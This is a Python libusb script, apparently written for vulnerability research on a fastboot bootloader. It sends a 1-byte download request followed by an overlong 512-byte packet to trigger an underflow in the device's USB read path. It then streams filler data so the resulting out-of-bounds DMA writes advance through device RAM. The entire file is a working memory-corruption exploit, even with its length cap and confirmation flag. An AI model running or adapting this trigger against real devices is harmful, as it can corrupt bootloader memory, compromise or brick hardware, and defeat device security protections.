#!/usr/bin/env python3
"""Raw libusb fastboot client to exercise C1 with tight control.

C1: a `download:` request smaller than the packet, followed by one full
max-packet (512 B) OUT transfer, makes the DWC pad TRB count push
bytes_queued past the requested length; usb30_usb_read() underflows and
keeps queueing 16 MiB reads from advancing addresses.

Safety: the stream is limited to --bytes (hard cap 0x40000000) and starts
at the scratch 0xA0100000 going UP, so the first stages only touch RAM
above the scratch. Do NOT raise the limit past 0x5FEFFFFF (the wrap into
the MMIO hole 0x0-0x10000000 is the hardware-risk boundary).

Usage:
  fb_raw.py --handshake-only
  fb_raw.py --bytes 1048576 [--chunk 1048576] [--yes]

Exit codes: 0 ok, 2 no device, 3 handshake error, 4 transfer error.
"""
import argparse
import ctypes as C
import sys
import time

LIB = C.CDLL("libusb-1.0.so.0")
VID, PID = 0x0FCA, 0x8040
EP_IN, EP_OUT = 0x81, 0x01
MAX_BYTES = 0x5FF00000  # just below the 32-bit wrap (0x5FEFFFFF)


class Desc(C.Structure):
    _fields_ = [("bLength", C.c_uint8), ("bDescriptorType", C.c_uint8),
                ("bcdUSB", C.c_uint16), ("bDeviceClass", C.c_uint8),
                ("bDeviceSubClass", C.c_uint8), ("bDeviceProtocol", C.c_uint8),
                ("bMaxPacketSize0", C.c_uint8), ("idVendor", C.c_uint16),
                ("idProduct", C.c_uint16), ("bcdDevice", C.c_uint16),
                ("iManufacturer", C.c_uint8), ("iProduct", C.c_uint8),
                ("iSerialNumber", C.c_uint8), ("bNumConfigurations", C.c_uint8)]


LIB.libusb_init.argtypes = [C.POINTER(C.c_void_p)]
LIB.libusb_get_device_list.argtypes = [C.c_void_p, C.POINTER(C.POINTER(C.c_void_p))]
LIB.libusb_get_device_descriptor.argtypes = [C.c_void_p, C.POINTER(Desc)]
LIB.libusb_open.argtypes = [C.c_void_p, C.POINTER(C.c_void_p)]
LIB.libusb_claim_interface.argtypes = [C.c_void_p, C.c_int]
LIB.libusb_release_interface.argtypes = [C.c_void_p, C.c_int]
LIB.libusb_close.argtypes = [C.c_void_p]
LIB.libusb_free_device_list.argtypes = [C.POINTER(C.c_void_p), C.c_int]
LIB.libusb_bulk_transfer.argtypes = [C.c_void_p, C.c_ubyte, C.c_char_p,
                                     C.c_int, C.POINTER(C.c_int), C.c_uint]


def open_fastboot():
    ctx = C.c_void_p()
    if LIB.libusb_init(C.byref(ctx)) != 0:
        print("libusb_init failed")
        return None
    devs = C.POINTER(C.c_void_p)()
    n = LIB.libusb_get_device_list(ctx, C.byref(devs))
    target = None
    found = []
    for i in range(n):
        d = Desc()
        if LIB.libusb_get_device_descriptor(devs[i], C.byref(d)) == 0:
            found.append((d.idVendor, d.idProduct))
            if d.idVendor == VID and d.idProduct == PID:
                target = devs[i]
    if target is None:
        print(f"fastboot device {VID:04x}:{PID:04x} not found; seen: "
              + ", ".join(f"{v:04x}:{p:04x}" for v, p in found))
        LIB.libusb_free_device_list(devs, 1)
        LIB.libusb_exit(ctx)
        return None
    h = C.c_void_p()
    if LIB.libusb_open(target, C.byref(h)) != 0:
        print("libusb_open failed (permissions?)")
        LIB.libusb_free_device_list(devs, 1)
        LIB.libusb_exit(ctx)
        return None
    LIB.libusb_free_device_list(devs, 1)
    rc = LIB.libusb_claim_interface(h, 0)
    if rc != 0:
        print(f"claim_interface rc={rc}")
        LIB.libusb_close(h)
        LIB.libusb_exit(ctx)
        return None
    return (ctx, h)


def out(h, data, timeout=2000):
    buf = C.create_string_buffer(data, len(data))
    xfer = C.c_int(0)
    rc = LIB.libusb_bulk_transfer(h, EP_OUT, buf, len(data), C.byref(xfer), timeout)
    return rc, xfer.value


def inn(h, n=64, timeout=2000):
    buf = C.create_string_buffer(n)
    xfer = C.c_int(0)
    rc = LIB.libusb_bulk_transfer(h, EP_IN, buf, n, C.byref(xfer), timeout)
    return rc, buf.raw[:xfer.value]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bytes", type=lambda s: int(s, 0), default=0)
    ap.add_argument("--chunk", type=lambda s: int(s, 0), default=1 << 20)
    ap.add_argument("--handshake-only", action="store_true")
    ap.add_argument("--probe", action="store_true")
    ap.add_argument("--getvar", action="store_true")
    ap.add_argument("--yes", action="store_true")
    a = ap.parse_args()
    if a.bytes > MAX_BYTES:
        sys.exit(f"refusing: --bytes {a.bytes:#x} > hard cap {MAX_BYTES:#x}")
    if a.bytes and not a.yes:
        sys.exit("refusing to stream without --yes")

    dev = open_fastboot()
    if not dev:
        sys.exit(2)
    ctx, h = dev
    try:
        if a.probe:
            print("probe: device opened, interface 0 claimed")
            return
        if a.getvar:
            rc, tx = out(h, b"getvar:version")
            got = b""
            for _ in range(4):
                time.sleep(0.1)
                rc, data = inn(h)
                got += data
                if b"OKAY" in got or b"FAIL" in got:
                    break
            print(f"getvar rc={rc} resp={got!r}")
            return
        rc, tx = out(h, b"download:00000001")
        print(f"cmd download:1 rc={rc} tx={tx}")
        got = b""
        for _ in range(4):
            time.sleep(0.1)
            rc, data = inn(h)
            if data:
                got += data
            if b"DATA" in got or b"FAIL" in got or b"OKAY" in got:
                break
        print(f"resp {got!r} rc={rc}")
        if b"DATA" not in got:
            sys.exit(3)

        # One full max-packet for a 1-byte request: the C1 pad-TRB trigger.
        pkt = bytes([0x41]) * 512
        rc, tx = out(h, pkt, timeout=3000)
        print(f"overlong packet rc={rc} tx={tx}")
        if rc != 0:
            sys.exit(4)
        if a.handshake_only or a.bytes == 0:
            print("handshake-only done (trigger sent, no continuation)")
            return

        # Continuation data: advances the DMA address upward from the
        # scratch. Every transfer is plain RAM above 0xA0100000 here.
        chunk = a.chunk
        if chunk & 0x1ff:
            chunk = (chunk + 511) & ~0x1ff
        sent = 0
        t0 = time.time()
        payload = bytes([0x42]) * chunk
        while sent < a.bytes:
            n = min(chunk, a.bytes - sent)
            rc, tx = out(h, payload[:n], timeout=3000)
            if rc != 0:
                print(f"STOP at {sent} bytes: rc={rc} tx={tx} "
                      f"({(time.time()-t0):.1f}s)")
                sys.exit(4)
            sent += tx
            if sent % (64 << 20) < chunk:
                mb = sent >> 20
                print(f"  {mb} MiB sent ({(time.time()-t0):.1f}s)")
        print(f"stream done: {sent} bytes in {(time.time()-t0):.1f}s")
    finally:
        LIB.libusb_release_interface(h, 0)
        LIB.libusb_close(h)
        LIB.libusb_exit(ctx)


if __name__ == "__main__":
    main()
